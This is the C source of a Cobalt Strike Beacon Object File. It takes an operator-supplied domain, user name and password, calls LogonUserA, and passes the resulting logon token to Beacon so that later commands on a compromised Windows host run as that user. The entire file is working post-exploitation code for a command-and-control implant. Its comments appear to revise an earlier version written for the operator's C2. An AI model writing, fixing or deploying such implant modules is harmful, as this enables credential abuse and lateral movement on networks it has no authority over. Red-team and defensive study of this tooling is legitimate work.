// luser.c - BOF to attempt LogonUserA and use the token
#include <windows.h>
#include "beacon.h"

/* Proper prototypes using BOF import naming convention */
WINADVAPI BOOL WINAPI ADVAPI32$LogonUserA(
    LPCSTR lpszUsername,
    LPCSTR lpszDomain,
    LPCSTR lpszPassword,
    DWORD  dwLogonType,
    DWORD  dwLogonProvider,
    PHANDLE phToken
);

WINBASEAPI BOOL WINAPI KERNEL32$CloseHandle(HANDLE hObject);
WINBASEAPI DWORD WINAPI KERNEL32$GetLastError(VOID);

/* BOF entry point */
void go(char *buff, int len) {
    datap parser;
    char *domain = NULL;
    char *user = NULL;
    char *pass = NULL;
    HANDLE hToken = NULL;

    /* Parse arguments (beacon.h: BeaconDataParse expects datap *parser, char *buffer, int size) */
    BeaconDataParse(&parser, buff, len);

    /* Extract in the same order the caller packed them.
       Your original code extracted domain first, then user, then pass.
       If your C2 packs them in a different order, change extraction accordingly. */
    domain = BeaconDataExtract(&parser, NULL);
    user   = BeaconDataExtract(&parser, NULL);
    pass   = BeaconDataExtract(&parser, NULL);

    /* Basic validation */
    if (!user || !domain || !pass) {
        BeaconPrintf(CALLBACK_ERROR, "Missing required arguments (user/domain/pass).");
        return;
    }

    if (!BeaconIsAdmin()) {
        BeaconPrintf(CALLBACK_ERROR, "You must be an admin to use this!");
        return;
    }

    /* Attempt to logon: LogonUserA(username, domain, password, ...) */
    if (ADVAPI32$LogonUserA(user, domain, pass,
                           LOGON32_LOGON_INTERACTIVE,
                           LOGON32_PROVIDER_DEFAULT,
                           &hToken)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] LogonUserA succeeded, token: %p", hToken);

        /* Tell Beacon to use this token for subsequent operations */
        BeaconUseToken(hToken);

        /* Close local handle to avoid token leak (BeaconUseToken duplicates/uses it internally). */
        KERNEL32$CloseHandle(hToken);
    } else {
        DWORD err = KERNEL32$GetLastError();
        BeaconPrintf(CALLBACK_ERROR, "[-] LogonUserA failed: %u", err);
    }
}
